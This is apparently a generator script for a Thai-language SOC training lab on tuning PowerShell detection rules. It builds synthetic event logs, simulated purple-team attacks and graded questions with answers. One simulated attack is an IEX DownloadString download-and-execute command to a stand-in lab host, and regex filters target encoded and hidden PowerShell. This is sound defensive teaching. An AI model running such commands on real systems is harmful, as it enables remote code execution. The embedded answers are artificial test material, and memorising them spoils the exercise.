// D2-L01 "จูน detection rule" — process events: PowerShell ปกติจำนวนมาก + การจำลองของ purple team 4 แบบ; ผู้เรียนวัด TP/FP/FN แล้วเขียน rule ใหม่
import { rng, build, Q, T, clock, hms, pad } from './lib.mjs'
const { ri, pick } = rng(4201)
const rows = []
const add = (t, host, user, parent, proc, cmd) => rows.push([t, host, user, parent, proc, cmd])
const day = () => ri(hms(7, 0, 0), hms(19, 0, 0))
const ws = Array.from({ length: 40 }, (_, i) => `WS-0${pad(i + 1)}`)
for (let i = 0; i < 2800; i++) add(day(), pick(ws), pick(['anan', 'boy', 'chai', 'dao', 'fon']), 'explorer.exe', pick(['chrome.exe', 'WINWORD.EXE', 'EXCEL.EXE', 'OUTLOOK.EXE']), 'normal start')
for (let i = 0; i < 150; i++) add(day(), 'IT-ADMIN01', 'it-admin', 'explorer.exe', 'powershell.exe', 'powershell -File C:\\Scripts\\report.ps1')
for (let i = 0; i < 42; i++) add(day(), pick(ws), 'SYSTEM', 'ccmexec.exe', 'powershell.exe', 'powershell -NoProfile -enc SQBuAHYAZQBuAHQAbwByAHkA')
for (let i = 0; i < 24; i++) add(hms(7, 0, 0) + i * 1800, 'IT-ADMIN01', 'svc-inventory', 'taskeng.exe', 'powershell.exe', 'powershell -w hidden -File C:\\Scripts\\inventory.ps1')
for (let i = 0; i < 8; i++) add(day(), 'BUILD-01', 'svc-ci', 'java.exe', 'powershell.exe', "powershell -c (New-Object Net.WebClient).DownloadString('http://repo.corp.example/tools.ps1')")
// การจำลองของ purple team (ข้อความเข้ารหัสเป็นตัวอย่างไม่ทำอะไร)
const attacks = [
  ['A1', hms(10, 15, 0), 'WS-007', 'dao', 'WINWORD.EXE', 'powershell -enc VwByAGkAdABlAC0ASABvAHMAdAAgAHQAZQBzAHQA'],
  ['A2', hms(11, 30, 0), 'WS-019', 'boy', 'wscript.exe', "powershell -c IEX (New-Object Net.WebClient).DownloadString('http://purple.lab.example/t.txt')"],
  ['A3', hms(14, 0, 0), 'WS-031', 'fon', 'explorer.exe', 'powershell -w hidden -File C:\\Users\\Public\\t.ps1'],
  ['A4', hms(15, 45, 0), 'SRV-02', 'SYSTEM', 'services.exe', 'powershell -enc VwByAGkAdABlAC0ASABvAHMAdAAgAHQAZQBzAHQA'],
]
for (const [, t, host, user, parent, cmd] of attacks) add(t, host, user, parent, 'powershell.exe', cmd)
rows.sort((a, b) => a[0] - b[0])
const csv = 'time,host,user,parent,process,cmdline\n' + rows.map((r) => [clock(r[0]), ...r.slice(1)].join(',')).join('\n') + '\n'
const v1 = rows.filter((r) => r[4] === 'powershell.exe').length
const sus = rows.filter((r) => r[4] === 'powershell.exe' && /-enc|DownloadString|-w hidden/.test(r[5])).length
const exercise = 'บันทึกการจำลองของ purple team (ground truth)\n' + attacks.map(([id, t, h, u]) => `${id}  ${clock(t)}  ${h}  user=${u}  technique=T1059.001`).join('\n') + '\n'
const rule1 = '# rule ปัจจุบัน (v1)\ntitle: Any PowerShell\ncondition: process == powershell.exe\nlevel: high\n\n# ร่างของเพื่อนร่วมทีม (v2)\ntitle: PowerShell from Word\ncondition: process == powershell.exe and parent == WINWORD.EXE\nlevel: high\n'
console.log({ events: rows.length, v1, sus, tuned: attacks.length })
const tuned = `awk -F, '$5=="powershell.exe" && $6 ~ /-enc|DownloadString|-w hidden/ && !($4=="ccmexec.exe" && $3=="SYSTEM") && !($4=="taskeng.exe" && $3=="svc-inventory") && !($4=="java.exe" && $3=="svc-ci")' evidence/events.csv > report/tuned-alerts.csv`
build({
  id: 'D2-L01', module: 'D2', minutes: 60, title: 'จูน Detection Rule: จาก alert ล้นจอ ให้เหลือเรื่องจริงโดยไม่ตาบอด', dirs: ['/home/somchai/evidence', '/home/somchai/report'],
  story: `rule "PowerShell ทุกตัว" ส่ง alert จนทีม SOC เลิกอ่าน วันนี้ purple team จำลอง T1059.001 ไว้ ${attacks.length} แบบ (evidence/exercise-log.txt) คุณมี process events (evidence/events.csv ${rows.length} รายการ) และ rule เดิม (evidence/rules.txt) งาน: วัด rule เดิม → ดูว่าร่าง v2 หลุดอะไร → เขียน rule ใหม่ที่จับครบทั้ง 4 แบบและไม่มี false positive ระวังข้อยกเว้นที่กว้างเกินไป`,
  files: [{ path: '/home/somchai/evidence/events.csv', content: csv }, { path: '/home/somchai/evidence/exercise-log.txt', content: exercise }, { path: '/home/somchai/evidence/rules.txt', content: rule1 },
    { path: '/home/somchai/notes-README.txt', content: 'คอลัมน์: $1 time, $2 host, $3 user, $4 parent, $5 process, $6 cmdline\nawk ใช้ ~ (ตรง regex), && , !( ... ) ได้\n' }],
  goals: [
    T('g1', 'จัดกลุ่ม alert ของ v1 ตาม parent ดูว่ากลุ่มไหนใหญ่', { type: 'ran', re: 'powershell.*(sort|c\\[)' }, [`awk -F, '$5=="powershell.exe" {c[$4]++} END{for(k in c) print c[k], k}' evidence/events.csv`, 'นับด้วย array c[$4]++', 'ต่อด้วย sort -n ได้']),
    Q('q1', 'rule v1 แจ้งเตือนกี่ครั้ง', v1, [`awk -F, '$5=="powershell.exe"' evidence/events.csv | wc -l`, 'นับเฉพาะ process = powershell.exe', 'มากกว่า 200']),
    Q('q2', 'ในจำนวนนั้นเป็น false positive กี่ครั้ง', v1 - attacks.length, ['เทียบกับ exercise-log.txt', 'FP = ทั้งหมด - TP', 'recall ของ v1 คือ 100%']),
    Q('q3', 'ร่าง v2 (parent = WINWORD.EXE) หลุดการจำลองกี่แบบ (FN)', 3, [`awk -F, '$4=="WINWORD.EXE" && $5=="powershell.exe"' evidence/events.csv`, 'เทียบกับ 4 แบบ', 'มากกว่าครึ่ง']),
    Q('q4', 'กรองด้วยคำสั่งน่าสงสัย (-enc, DownloadString, -w hidden) อย่างเดียว ยังได้ alert กี่ครั้ง', sus, [`awk -F, '$5=="powershell.exe" && $6 ~ /-enc|DownloadString|-w hidden/' evidence/events.csv | wc -l`, 'ยังไม่ต้องยกเว้นอะไร', 'น้อยกว่า 100']),
    Q('q5', 'ถ้ายกเว้น user=SYSTEM ทั้งหมดเพื่อลด noise การจำลองบนเครื่องใดจะหลุด', 'SRV-02', ['grep SYSTEM evidence/exercise-log.txt', 'ดู A4', 'เป็น server']),
    T('t1', 'บันทึกผล rule ใหม่ลง report/tuned-alerts.csv ให้เหลือเฉพาะการจำลองทั้ง 4 (ไม่มี FP)', { type: 'fileLines', path: '/home/somchai/report/tuned-alerts.csv', re: '^[0-9:]+,(WS-007|WS-019|WS-031|SRV-02),.*powershell', min: 4 }, [tuned, 'ยกเว้นด้วย parent และ user พร้อมกัน', 'มีงานปกติสามกลุ่ม: ccmexec, taskeng, java']),
    T('t2', 'เขียน report/rule.yml แบบ Sigma ให้มี title, selection, filter, falsepositives, level และ attack.t1059.001', { type: 'fileHas', path: '/home/somchai/report/rule.yml', all: ['title', 'selection', 'filter', 'falsepositives', 'level', 'attack\\.t1059\\.001'] }, ['echo "title: Suspicious PowerShell" > report/rule.yml', 'ดูตัวอย่างในบท D2-02', 'ต่อบรรทัดด้วย >>']),
    T('t3', 'สรุปผลทดสอบลง report/result.txt ให้มี TP=4, FP=0, FN=0', { type: 'fileHas', path: '/home/somchai/report/result.txt', all: ['TP=4', 'FP=0', 'FN=0'] }, ['echo "TP=4" >> report/result.txt', 'ตัวเลขนี้วัดจาก 4 แบบที่ทดสอบเท่านั้น', 'เขียนข้อจำกัดต่อท้ายด้วย']),
  ],
  debrief: `สรุป: v1 แจ้ง ${v1} ครั้ง มีของจำลอง ${attacks.length} (precision ต่ำมาก); v2 แคบเกิน จับได้ 1 จาก 4; กรองตามคำสั่งเหลือ ${sus} ครั้ง แล้วยกเว้นสามกลุ่มงานปกติด้วย parent คู่กับ user จึงเหลือ 4. ข้อจำกัดที่ต้องเขียนในรายงาน: TP=4 FP=0 FN=0 เป็นผลกับข้อมูลวันนี้และ 4 แบบที่ทดสอบ; rule ยังไม่จับพารามิเตอร์ย่อ (-e, -ec) ตัวพิมพ์ต่างกัน หรือสคริปต์ที่ไม่มีคำเหล่านี้; ข้อยกเว้นยังเลียนแบบได้ถ้าผู้โจมตีได้บัญชีนั้น ควรเสริมด้วย Script Block Logging และ path ของสคริปต์ (D2-04, D2-05).`,
})
